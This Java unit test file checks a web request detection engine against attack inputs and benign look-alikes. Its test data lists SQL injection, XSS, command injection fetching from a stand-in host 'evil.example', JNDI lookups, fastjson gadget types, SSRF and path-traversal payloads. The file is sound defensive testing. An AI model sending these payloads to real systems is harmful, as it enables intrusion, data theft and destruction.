package io.github.zhangyunan1994.requestguard.core;

import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.MethodSource;
import org.junit.jupiter.params.provider.ValueSource;

import java.net.URLEncoder;
import java.util.Collections;
import java.util.List;
import java.util.stream.Stream;

import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.junit.jupiter.api.Assertions.fail;

class DefaultRulesTest {

    private final DetectionEngine engine = DetectionEngine.defaultEngine();

    static Stream<Arguments> maliciousQueryPayloads() {
        return Stream.of(
                Arguments.of("1' OR '1'='1", "sqli-tautology"),
                Arguments.of("1' or '1'='1'", "sqli-tautology"),
                Arguments.of("1 OR 1=1", "sqli-tautology"),
                Arguments.of("1 union select username from users--", "sqli-union-select"),
                Arguments.of("x'; DROP TABLE members--", "sqli-stacked-query"),
                Arguments.of("1 AND SLEEP(5)", "sqli-time-based"),
                Arguments.of("1;WAITFOR DELAY '00:00:05'", "sqli-time-based"),
                Arguments.of("admin'--", "sqli-comment-bypass"),
                Arguments.of("<script>alert(1)</script>", "xss-script-tag"),
                Arguments.of("<img src=x onerror=alert(1)>", "xss-tag-event-handler"),
                Arguments.of("<svg onload=alert(1)>", "xss-tag-event-handler"),
                Arguments.of("javascript:alert(document.cookie)", "xss-javascript-uri"),
                Arguments.of("data:text/html;base64,PHNjcmlwdD4=", "xss-data-uri"),
                Arguments.of("onerror=alert(1)", "xss-event-handler"),
                Arguments.of("; wget http://evil.example/sh", "cmd-pipe-exec"),
                Arguments.of("$(curl http://evil.example/)", "cmd-pipe-exec"),
                Arguments.of("`rm -rf /tmp/x`", "cmd-pipe-exec"),
                Arguments.of("${jndi:ldap://evil.example/a}", "jndi-lookup"),
                Arguments.of("${lower:ja", "jndi-evasion"),
                Arguments.of("${7*7}", "ssti-math-probe"),
                Arguments.of("{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"}", "fastjson-autotype"),
                Arguments.of("{\"@type\":\"Lcom.sun.rowset.JdbcRowSetImpl;\"}", "fastjson-autotype"),
                Arguments.of("{\"@type\":\"java.lang.Class\",\"val\":\"com.x.Gadget\"}", "fastjson-autotype"),
                Arguments.of("{\"@type\":[\"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource\"]}", "fastjson-autotype"),
                Arguments.of("callback=window.__pwned='XSS'", "xss-jsonp-callback"),
                Arguments.of("callback=x;alert(1)", "xss-jsonp-callback"),
                Arguments.of("url=http://169.254.169.254/latest/meta-data/", "ssrf-cloud-metadata"),
                Arguments.of("url=gopher://127.0.0.1:6379/_info", "ssrf-exotic-scheme"),
                Arguments.of("file=file:///etc/passwd", "ssrf-common-scheme"),
                Arguments.of("url=http://192.168.10.25:8080/admin", "ssrf-internal-target"),
                Arguments.of("list-type=2&max-keys=1000", "probe-bucket-enumeration"),
                Arguments.of("line1\nline2", "log-forging")
        );
    }

    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("maliciousQueryPayloads")
    void detectsMaliciousQueryPayload(String payload, String expectedRuleId) throws Exception {
        String encoded = URLEncoder.encode(payload, "UTF-8");
        HttpRequestSnapshot snapshot = HttpRequestSnapshot.builder("GET", "/api/search")
                .rawQuery("q=" + encoded)
                .parameter("q", Collections.singletonList(payload))
                .build();

        List<Match> matches = engine.inspect(snapshot);

        assertTrue(matches.stream().anyMatch(m -> m.rule().id().equals(expectedRuleId)),
                () -> "payload [" + payload + "] expected rule [" + expectedRuleId + "] but got " + matches);
    }

    static Stream<Arguments> maliciousUris() {
        return Stream.of(
                Arguments.of("/download/../../../../etc/passwd", "pt-dotdot"),
                Arguments.of("/files/..%2fetc%2fpasswd", "pt-encoded"),
                Arguments.of("/files/..%c0%afetc/passwd", "pt-encoded"),
                Arguments.of("/wp-login.php", "probe-php-files"),
                Arguments.of("/.env", "probe-common-paths"),
                Arguments.of("/phpmyadmin/index.php", "probe-common-paths"),
                Arguments.of("/actuator/env", "probe-management-paths"),
                Arguments.of("/actuator/heapdump", "probe-management-paths"),
                Arguments.of("/druid/index.html", "probe-management-paths"),
                Arguments.of("/swagger-ui.html", "probe-management-paths")
        );
    }

    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("maliciousUris")
    void detectsMaliciousUri(String uri, String expectedRuleId) {
        HttpRequestSnapshot snapshot = HttpRequestSnapshot.builder("GET", uri).build();

        List<Match> matches = engine.inspect(snapshot);

        assertTrue(matches.stream().anyMatch(m -> m.rule().id().equals(expectedRuleId)),
                () -> "uri [" + uri + "] expected rule [" + expectedRuleId + "] but got " + matches);
    }

    static Stream<Arguments> maliciousHeadersAndBodies() {
        return Stream.of(
                Arguments.of("User-Agent", "sqlmap/1.7.2#stable (http://sqlmap.org)", "scanner-user-agent"),
                Arguments.of("User-Agent", "Mozilla/5.0 Nikki (Nikto/2.5.0)", "scanner-user-agent"),
                Arguments.of("Referer", "https://evil.example/${jndi:ldap://x}", "jndi-lookup")
        );
    }

    @ParameterizedTest(name = "[{index}] {1}")
    @MethodSource("maliciousHeadersAndBodies")
    void detectsMaliciousHeader(String headerName, String headerValue, String expectedRuleId) {
        HttpRequestSnapshot snapshot = HttpRequestSnapshot.builder("GET", "/api/search")
                .header(headerName, headerValue)
                .build();

        List<Match> matches = engine.inspect(snapshot);

        assertTrue(matches.stream().anyMatch(m -> m.rule().id().equals(expectedRuleId)),
                () -> "header [" + headerName + ": " + headerValue + "] expected rule [" + expectedRuleId
                        + "] but got " + matches);
    }

    static Stream<Arguments> maliciousBodies() {
        return Stream.of(
                Arguments.of("{\"name\":\"bob' OR '1'='1\"}", "sqli-tautology"),
                Arguments.of("{\"comment\":\"<script>alert(1)</script>\"}", "xss-script-tag"),
                Arguments.of("{\"cmd\":\"x'; DROP TABLE logs;--\"}", "sqli-stacked-query")
        );
    }

    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("maliciousBodies")
    void detectsMaliciousJsonBody(String body, String expectedRuleId) {
        HttpRequestSnapshot snapshot = HttpRequestSnapshot.builder("POST", "/api/echo")
                .body(body)
                .build();

        List<Match> matches = engine.inspect(snapshot);

        assertTrue(matches.stream().anyMatch(m -> m.rule().id().equals(expectedRuleId)),
                () -> "body [" + body + "] expected rule [" + expectedRuleId + "] but got " + matches);
    }

    @ParameterizedTest(name = "[{index}] {0}")
    @ValueSource(strings = {
            "spring boot filter tutorial",
            "how to select the best option",
            "select your language",
            "user@example.com",
            "naive cafe resume",
            "<b>bold</b> and <i>italic</i> text",
            "mode=online",
            "$(document).ready(function(){});",
            "C++ and python 3 developer",
            "the union of states will vote",
            "l'union fait la force",
            "O'Reilly books",
            "price >= 100",
            "sleep well tonight",
            "benchmark comparison of frameworks",
            "curl up with a good book",
            "cat videos on youtube",
            "oranges and apples taste",
            "100 + 200 = 300",
            "https://example.com/page?id=42&sort=asc",
            "update your profile settings",
            "framework=spring&version=3.4",
            "Ich moechte einen Kaffee",
            "日本語のテキスト",
            "{\"@type\":\"text\"}",
            "{\"@type\":\"Person\",\"name\":\"alice\"}",
            "{\"@type\":\"https://schema.org/Person\"}",
            "{\"@type\":\"dc:Creator\"}",
            "callback=CB9182",
            "callback=jQuery112309_1712038412345",
            "callback=app.response",
            "redirect_uri=https://app.example.com/oauth2/callback"
    })
    void benignTrafficTriggersNoRule(String input) {
        HttpRequestSnapshot snapshot = HttpRequestSnapshot.builder("GET", "/api/search")
                .rawQuery("q=" + input)
                .parameter("q", Collections.singletonList(input))
                .body(input)
                .header("User-Agent",
                        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
                .build();

        List<Match> matches = engine.inspect(snapshot);

        if (!matches.isEmpty()) {
            fail("benign input [" + input + "] unexpectedly matched " + matches);
        }
    }

    /**
     * Realistic content that legitimately contains attack-shaped prose; these produce
     * MEDIUM (monitor-only) findings but must never reach HIGH severity.
     */
    @ParameterizedTest(name = "[{index}] {0}")
    @ValueSource(strings = {
            "select the best plan from the list",
            "SELECT * FROM users WHERE id = ?",
            "<iframe src=\"https://www.youtube.com/embed/123\"></iframe>",
            "onclick= attribute explained",
            "url=http://10.0.0.5:8080/metrics",
            "/actuator/health",
            "/actuator/prometheus"
    })
    void attackShapedProbesStayBelowHighSeverity(String input) {
        HttpRequestSnapshot snapshot = HttpRequestSnapshot.builder("GET", input)
                .rawQuery("q=" + input)
                .parameter("q", Collections.singletonList(input))
                .body(input)
                .build();

        List<Match> matches = engine.inspect(snapshot);

        assertTrue(matches.stream().allMatch(m -> m.rule().severity() == Severity.MEDIUM
                        || m.rule().severity() == Severity.LOW),
                () -> "input [" + input + "] should only trigger low/medium rules but got " + matches);
    }
}
